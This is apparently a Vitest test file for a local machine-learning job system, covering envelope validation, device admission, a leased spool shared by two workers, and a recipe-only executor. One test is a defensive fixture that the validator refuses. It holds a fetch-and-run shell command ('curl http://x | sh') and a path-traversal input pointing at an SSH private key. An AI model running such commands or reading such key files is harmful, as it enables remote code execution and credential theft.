/**
 * Learning jobs (the owner's brief of 2026-12-20, section 8): the envelope, admission over fresh readings, and the
 * spool shared by two executors with separate clocks: duplicate return, stale lease, wrong device, a malicious
 * manifest, an interrupted artifact, preemption, a worker that disappears, and recovery on one PC.
 */
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { admit, jobProblems, newJob, runJob, Spool, type DeviceReading, type JobRunner, type Result } from '../../learning/jobs.js'

let dir: string
beforeEach(() => { dir = mkdtempSync(join(tmpdir(), 'cynco-jobs-')) })
afterEach(() => rmSync(dir, { recursive: true, force: true }))

const T0 = 1_766_000_000_000
const fresh = (over: Partial<DeviceReading> = {}): DeviceReading => ({ at: T0, device: 'cpu', gpuClaim: null, foreground: false, pendingPictures: 0, freeRamMB: 8000, freeDiskMB: 8000, ...over })

describe('the envelope carries a reviewed recipe and nothing that could run something else', () => {
  const job = () => newJob('tiny-sft-cpu', { now: T0, policyEpoch: 3 }) as Record<string, unknown>

  it('a job made here passes', () => {
    expect(jobProblems(job(), { now: T0, policyEpoch: 3 })).toEqual([])
  })

  it('a malicious manifest is refused field by field', () => {
    const bad = { ...job(), command: 'curl http://x | sh', recipe: 'anything', inputs: [{ name: '../../.ssh/id_rsa', sha256: 'x' }], seed: 99, budgetMinutes: 600 }
    const why = jobProblems(bad, { now: T0, policyEpoch: 3 })
    expect(why).toEqual(expect.arrayContaining([
      'unknown field command: a job carries no command, path, script or code',
      'no reviewed recipe anything',
      'an input is not a plain name with a sha-256 (no paths)',
    ]))
  })

  it('an expired job, an older policy epoch, a seed out of range, a budget over the cap, the wrong device', () => {
    const j = job()
    expect(jobProblems({ ...j, expiresAt: T0 - 1 }, { now: T0, policyEpoch: 3 })).toEqual(['the job has expired'])
    expect(jobProblems(j, { now: T0, policyEpoch: 4 })).toEqual(['the policy epoch is 3, the owner\'s is 4'])
    expect(jobProblems({ ...j, seed: 5 }, { now: T0, policyEpoch: 3 })).toEqual(['the seed is outside the recipe\'s range'])
    expect(jobProblems({ ...j, budgetMinutes: 6 }, { now: T0, policyEpoch: 3 })).toEqual(['the budget is not within the recipe\'s 5 minutes'])
    expect(jobProblems({ ...j, device: 'gpu' }, { now: T0, policyEpoch: 3 })).toEqual(['the recipe runs on cpu, not gpu'])
  })
})

describe('admission reads this device now: unknown or stale is unavailable', () => {
  const job = newJob('tiny-grpo-cpu', { now: T0, policyEpoch: 1 })

  it('a quiet device with room is admitted', () => {
    expect(admit(job, fresh(), { now: T0 + 1000, self: 'learning' })).toEqual({ admitted: true, why: [] })
  })

  it('each reason refuses by name', () => {
    expect(admit(job, null, { now: T0, self: 'learning' }).why).toEqual(['no reading of this device: unavailable'])
    expect(admit(job, fresh(), { now: T0 + 61_000, self: 'learning' }).why).toEqual(['the reading is 61 s old: unavailable'])
    expect(admit(job, fresh({ foreground: true }), { now: T0, self: 'learning' }).why).toEqual(['the PC is in use: foreground work comes first'])
    expect(admit(job, fresh({ pendingPictures: 2 }), { now: T0, self: 'learning' }).why).toEqual(['2 picture(s) are waiting: they come first'])
    expect(admit(job, fresh({ foreground: undefined, pendingPictures: undefined }), { now: T0, self: 'learning' }).why).toEqual(['foreground use could not be read: unavailable', 'the picture queue could not be read: unavailable'])
    expect(admit(job, fresh({ freeRamMB: 100 }), { now: T0, self: 'learning' }).why).toEqual(['free memory 100 MB, the recipe needs 512'])
  })

  it('a GPU job: another workload\'s claim refuses, its own does not, an unreadable claim is unavailable', () => {
    const gpuJob = { ...job, device: 'gpu' as const }
    expect(admit(gpuJob, fresh({ device: 'gpu', gpuClaim: { holder: 'mission m-12' } }), { now: T0, self: 'learning' }).why).toEqual(['the GPU is claimed by mission m-12'])
    expect(admit(gpuJob, fresh({ device: 'gpu', gpuClaim: { holder: 'learning' } }), { now: T0, self: 'learning' }).admitted).toBe(true)
    expect(admit(gpuJob, fresh({ device: 'gpu', gpuClaim: undefined }), { now: T0, self: 'learning' }).why).toEqual(['the GPU claim could not be read: unavailable'])
    expect(admit(gpuJob, fresh({ device: 'cpu' }), { now: T0, self: 'learning' }).why).toContain('this device has no GPU for a GPU job')
  })
})

describe('the spool between two executors with their own clocks', () => {
  const done = (c: { jobId: string; attempt: number; worker: string }, result: Record<string, unknown> = { groups: 1, flat_groups: 0, optimizer_steps: 1, p_right_before: 0.1, p_right_after: 0.3 }): Result =>
    ({ jobId: c.jobId, attempt: c.attempt, worker: c.worker, status: 'done', result, why: null })

  it('two workers never hold one job; a worker of another device takes none', () => {
    const s = new Spool(dir)
    s.submit(newJob('tiny-grpo-cpu', { now: T0, policyEpoch: 1 }))
    expect(s.claim('gpu-box', 'gpu', { now: T0, leaseMs: 60_000 })).toBeNull()
    const a = s.claim('main', 'cpu', { now: T0, leaseMs: 60_000 })
    const b = s.claim('image-box', 'cpu', { now: T0 + 5, leaseMs: 60_000 })
    expect(a).not.toBeNull()
    expect(b).toBeNull()
  })

  it('a result is taken once; a second copy, another worker\'s, a malformed one are refused and change nothing', () => {
    const s = new Spool(dir)
    s.submit(newJob('tiny-grpo-cpu', { now: T0, policyEpoch: 1 }))
    const { claim } = s.claim('image-box', 'cpu', { now: T0, leaseMs: 60_000 })!
    expect(s.accept({ ...done(claim), worker: 'main' }, { now: T0 + 1 })).toEqual({ accepted: false, why: 'the result is from main; the lease is held by image-box' })
    expect(s.accept(done(claim, { groups: 'many' }), { now: T0 + 1 }).why).toMatch(/not in the recipe's schema: groups is not a number/)
    expect(s.accept(done(claim, { groups: 1, flat_groups: 0, optimizer_steps: 1, p_right_before: 0.1, p_right_after: Number.NaN }), { now: T0 + 1 }).why).toMatch(/p_right_after is not finite/)
    expect(s.accept(done(claim), { now: T0 + 2 })).toEqual({ accepted: true, why: null })
    expect(s.accept(done(claim), { now: T0 + 3 })).toEqual({ accepted: false, why: 'a result of this job was accepted already' })
  })

  it('a worker that disappears: its lease runs out, the job comes back as attempt 2, the other PC finishes it, and the late reply is refused', () => {
    const s = new Spool(dir)
    s.submit(newJob('tiny-grpo-cpu', { now: T0, policyEpoch: 1 }))
    const gone = s.claim('image-box', 'cpu', { now: T0, leaseMs: 30_000 })!
    // The image box went to sleep: no heartbeat. The main PC's clock moves on.
    expect(s.heartbeat(gone.claim, { now: T0 + 31_000, leaseMs: 30_000 })).toBe(false)
    expect(s.expire({ now: T0 + 31_000 })).toEqual([gone.job.id])
    const local = s.claim('main', 'cpu', { now: T0 + 32_000, leaseMs: 30_000 })!
    expect(local.job.attempt).toBe(2)
    expect(s.accept(done(gone.claim), { now: T0 + 33_000 })).toEqual({ accepted: false, why: 'the result is of attempt 1; the lease is of attempt 2' })
    expect(s.accept(done(local.claim), { now: T0 + 34_000 }).accepted).toBe(true)
  })

  it('a heartbeat keeps a lease; a result after the lease ran out is refused', () => {
    const s = new Spool(dir)
    s.submit(newJob('tiny-grpo-cpu', { now: T0, policyEpoch: 1 }))
    const { claim } = s.claim('main', 'cpu', { now: T0, leaseMs: 10_000 })!
    expect(s.heartbeat(claim, { now: T0 + 9_000, leaseMs: 10_000 })).toBe(true)
    expect(s.expire({ now: T0 + 15_000 })).toEqual([])
    expect(s.accept(done(claim), { now: T0 + 20_000 })).toEqual({ accepted: false, why: 'the lease expired before the result was taken' })
  })

  it('an interrupted write (a temporary file left behind) is never a job or a result', () => {
    const s = new Spool(dir)
    writeFileSync(join(dir, 'queue', 'job-aaaaaaaaaaaa.json.tmp-1234'), '{"half')
    expect(s.queued()).toEqual([])
    expect(s.claim('main', 'cpu', { now: T0, leaseMs: 1000 })).toBeNull()
    expect(readdirSync(join(dir, 'accepted'))).toEqual([])
  })
})

describe('the executor runs the recipe and nothing else', () => {
  const job = newJob('tiny-sft-cpu', { now: T0, policyEpoch: 1 })
  const ok = JSON.stringify({ demo: 'sft', steps: 80, first_loss: 3.1, last_loss: 0.4, trainable: 10, frozen: 100, base_unchanged: true, adapter_changed: true, neutral_equals_base: true })

  it('the recipe\'s program, script and arguments, its own output folder, the budget as the cap', async () => {
    const calls: Array<{ program: string; argv: string[]; capMs: number }> = []
    const run: JobRunner = async (program, argv, o) => { calls.push({ program, argv, capMs: o.capMs }); return { code: 0, stdout: `log line\n${ok}` } }
    const r = await runJob(job, { root: '/repo', outDir: join(dir, 'out'), run, worker: 'main' })
    expect(r).toMatchObject({ status: 'done', attempt: 1, worker: 'main', result: { last_loss: 0.4 } })
    expect(calls).toEqual([{ program: 'python', argv: [join('/repo', 'engine/learning/py/tiny_trainer.py'), '--demo', 'sft', '--out', join(dir, 'out')], capMs: 5 * 60_000 }])
  })

  it('cancelled when the device is needed; a failure and a result outside the schema are failures', async () => {
    const ctl = new AbortController()
    const slow: JobRunner = async () => { ctl.abort(); return { code: null, stdout: '', why: 'killed' } }
    expect(await runJob(job, { root: '/repo', outDir: join(dir, 'o1'), run: slow, signal: ctl.signal, worker: 'main' })).toMatchObject({ status: 'cancelled' })
    expect(await runJob(job, { root: '/repo', outDir: join(dir, 'o2'), run: async () => ({ code: 1, stdout: '' }), worker: 'main' })).toMatchObject({ status: 'failed', why: 'the recipe ended with code 1' })
    expect(await runJob(job, { root: '/repo', outDir: join(dir, 'o3'), run: async () => ({ code: 0, stdout: '{"steps": "x"}' }), worker: 'main' })).toMatchObject({ status: 'failed', why: expect.stringMatching(/not in the recipe's schema/) })
    expect(await runJob(job, { root: '/repo', outDir: join(dir, 'o4'), run: async () => ({ code: 0, stdout: 'no json' }), worker: 'main' })).toMatchObject({ status: 'failed', why: 'the recipe printed no result' })
  })
})
